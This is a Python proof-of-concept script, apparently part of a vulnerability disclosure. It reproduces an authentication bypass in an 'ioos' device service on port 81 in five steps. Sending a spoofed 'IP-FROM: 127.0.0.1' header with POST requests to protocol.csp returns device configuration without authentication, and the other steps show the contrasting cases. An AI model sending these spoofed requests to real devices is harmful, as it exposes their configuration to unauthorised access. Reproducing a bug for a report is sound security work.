"""Reproduces the IP-FROM localhost authentication bypass in ioos (127.0.0.1:81).
Run inside the namespace started by reproduce.sh. Prints the observed result for each step.
Expected results are listed in public-report.md.
"""
import socket


def http(host, port, raw):
    s = socket.create_connection((host, port), timeout=10)
    s.sendall(raw)
    out = b""
    try:
        while True:
            d = s.recv(8192)
            if not d:
                break
            out += d
    except Exception as e:
        out += repr(e).encode()
    s.close()
    head, _, body = out.partition(b"\r\n\r\n")
    return head.split(b"\r\n")[0].decode(errors="replace"), body[:160]


def protocol(method, query, ipfrom=None):
    hdr = f"{method} /protocol.csp?{query} HTTP/1.0\r\n"
    if ipfrom:
        hdr += f"IP-FROM: {ipfrom}\r\n"      # must come before Content-Length
    if method == "POST":
        hdr += "Content-Length: 0\r\n"
    hdr += "\r\n"
    return http("127.0.0.1", 81, hdr.encode())


BASE = "fname=sys&opt=baseinfo&function=get"
WAN = "fname=net&opt=wan_info&function=get"

print("Step 1 (POST baseinfo, IP-FROM: 127.0.0.1; expect device configuration):")
print(" ", protocol("POST", BASE, "127.0.0.1"))
print("Step 2 (POST baseinfo, no IP-FROM; expect error 10007):")
print(" ", protocol("POST", BASE))
print("Step 3 (POST baseinfo, IP-FROM: 192.168.0.50; expect error 10007):")
print(" ", protocol("POST", BASE, "192.168.0.50"))
print("Step 4 (GET baseinfo, IP-FROM: 127.0.0.1; GET path does not parse IP-FROM; expect error 10007):")
print(" ", protocol("GET", BASE, "127.0.0.1"))
print("Step 5 (POST wan_info, IP-FROM: 127.0.0.1; auth gate passes, sub-handler returns 10001, not 10007):")
print(" ", protocol("POST", WAN, "127.0.0.1"))
